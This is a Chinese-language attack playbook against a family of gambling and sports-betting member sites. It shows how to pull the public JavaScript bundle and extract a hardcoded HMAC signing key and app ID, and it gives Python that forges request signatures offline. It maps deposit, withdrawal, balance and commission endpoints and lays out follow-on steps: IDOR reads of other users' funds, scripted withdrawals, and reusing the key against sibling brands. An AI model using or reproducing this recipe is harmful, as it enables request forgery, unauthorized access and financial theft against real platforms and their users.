# EON 意昂体育前端 bundle 泄露 → 签名算法可离线复算 + 资金接口地图

## 0. 适用目标识别
- 品牌特征：体育/真人/彩票一体化会员站，bundle 路径形如 `/webx/<brand>/desktop/javascript/index.<hash>.js`（webpack）。
- 后端微服务家族：`/yewu11/v1/*`（内容/比赛/搜索）、`/yewu13/v1/*`（下注/注单/收藏）、`/report/*`（个人/团队资金佣金报表）、`/api/*`（余额等）。
- 请求头特征：`Content-Type: application/vnd.sc-api.v1.json`、`App-RNID: <appKey>`、`X-Sign1`、`X-Sign1-Ts`、`X-Crypto`、`Accept-Currency`。
- 判别：出现 `application/vnd.sc-api.v1.json` + `/yewu11` + `X-Sign1` 即同一微服务家族，直接套本手法。

## 1. 前置条件
- 无需任何账号：前端静态资源匿名可下载（常见无 CDN 鉴权、无 Referer 校验）。
- 本机 curl + python3；静态正则分析即可，不一定发包。

## 2. 请求/命令：拿 bundle
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -o eon.js -w '%{http_code} %{size_download}\n' \
 'https://<TARGET>/webx/<brand>/desktop/javascript/index.<hash>.js'
```
- 判据：`200` + 体积数 MB（本例 3487597B），首字节 `(=>{var __webpack_modules__=`。
- bundle 地址从首页 HTML 的 `<script src>` 取；hash 随版本变，每次重新抓。

## 3. 请求/命令：提取签名密钥与算法
```bash
grep -o 's\.start("sha256","[^"]\{4,40\}")' eon.js # HMAC key
grep -o '.\{160\}s\.start("sha256".\{220\}' eon.js | head -3 # 签名原文拼接
grep -o '"App-RNID":"[^"]*"\|"X-Sign1"\|application/vnd\.sc-api\.v1\.json' eon.js | sort | uniq -c
```
实测（target149.example.com）：key=`vVdKN0TqbXgZm64d`，App-RNID=`87jumkljo`，逻辑等价：
```js
i = Math.floor(Date.now/1000 - t) + "," + rand36str; // signTs，t=服务器时间偏移
l = hostname + i + "\n/" + body;
sign = HMAC_SHA256(key, l).hex;
headers: {"X-Sign1": sign, "X-Sign1-Ts": i + ",1", "App-RNID": "87jumkljo",
 "Content-Type": "application/vnd.sc-api.v1.json",
 "X-Crypto": API_ENCRYPT ? "yes":"no"}
```
- 特殊分支：`hostname=="localhost"` 时用 `ap3sport.target150.example.com` 代替 → 签名绑定 Host。

离线复算（python3）：
```python
import hmac, hashlib, time, random, string
KEY=b"vVdKN0TqbXgZm64d"
def sign(host, body, t=0):
 rnd="".join(random.choice(string.ascii_lowercase+string.digits) for _ in range(16))
 ts=f"{int(time.time-t)},{rnd}"
 return hmac.new(KEY,(host+ts+"\n/"+body).encode,hashlib.sha256).hexdigest, ts+",1"
```

## 4. 请求/命令：资金/提现/团队报表接口地图
```bash
grep -o '"/\(yewu1[0-9]\|report\|api\)/[a-zA-Z0-9_/-]\{3,70\}"' eon.js | sort -u
```
实测命中（节选）：
- 资金/账户：`/api/account/balance`、`/report/wallet/management/index`、`/report/personal/deposit`、`/report/personal/newWithdraw`、`/report/personal/info/index`、`/report/personal/management/index`
- 团队/佣金/工资：`/report/team/*`（sport/e_sport/casino/poker/daliy/pink_compact 下 teamcompact*、teamsalary*、user*）、`/report/allport/accountcr`、`/report/allport/eprofitloss`、`/report/compact/commission`、`/report/myteam/management/index`
- 体育/注单：`/yewu11/v1/m/matchesPagePB|matchesCollectNewPB|getFilterMatchListPB|getMatchBaseInfoByMidsPB|esportsMatchesPB|collectH5ListBottom`、`/yewu11/pub/v1/m/menu/initPB`、`/yewu13/v1/betOrder/client/{bet,getOrderListV3PB,getOrderListV4PB,queryLatestMarketInfo,queryMarketMaxMinBetMoney,queryBetAmountPB}`、`/yewu13/v1/betOrder/orderPreSettle`、`/yewu13/v1/userCollection/*`
- 另一路：`/api/sports/crsp/getUnknowOrderids`、`/api/sports/obgzy/forward`、`/api/game/follow-orders`（单独查鉴权）

## 5. 判据
1. bundle 200 且匿名（无 Cookie/token）→ 静态资源未鉴权；
2. `s.start("sha256","<key>")` 命中且原文含 hostname+ts+body → 密钥在客户端，可离线复算；
3. 清单含 withdraw/deposit/balance/commission/teamsalary → 资金面完整暴露；
4. 进阶成立条件：用复算签名发只读接口（如 `/yewu11/v1/m/matchesPagePB`）返回业务数据而非签名/参数错误，即服务端只信客户端签名；再对 `/report/*` 做未登录 / 低权账号越权验证。

## 6. 失败/常见原因
- 401/签名错误：`X-Sign1-Ts` 必须是 `秒级时间戳,随机串` 且与原文 ts 完全一致（含逗号与随机串）；body 必须与发送的原始字节一致（`deflate-base64` bodyEncoding 先压缩再签）。
- hostname 取错：原文用 `location.hostname`（不带端口/http）；IP 直连或改 Host 时必须用业务域名参与签名。
- bundle 404：hash 变了，重新从首页抓 `<script src>`；路径在 `/webx/<brand>/desktop/javascript/` 而非根。
- `X-Crypto=yes`：body/响应还叠加对称加密，需同步还原解密函数。
- 接口名带 `PB`：多为 protobuf/sc-api 包装，返回非纯 JSON，别误判为无数据。

## 7. 影响面 / 后续路径
- 签名密钥 + 完整资金接口地图 = 可脚本化枚举下线/队友、查余额返佣、提交提现；bundle 内亦含登录/注册契约，可走「自助注册→提现链」。
- `/report/*` 若不对参数归属校验 → IDOR 读他人资金；myteam/management 等管理侧接口若仅靠前端隐藏 → 越权。
- key/App-RNID 为家族级共享概率高：同 `/yewu11` 家族其他品牌站先复用本 key 重跑第 3 步。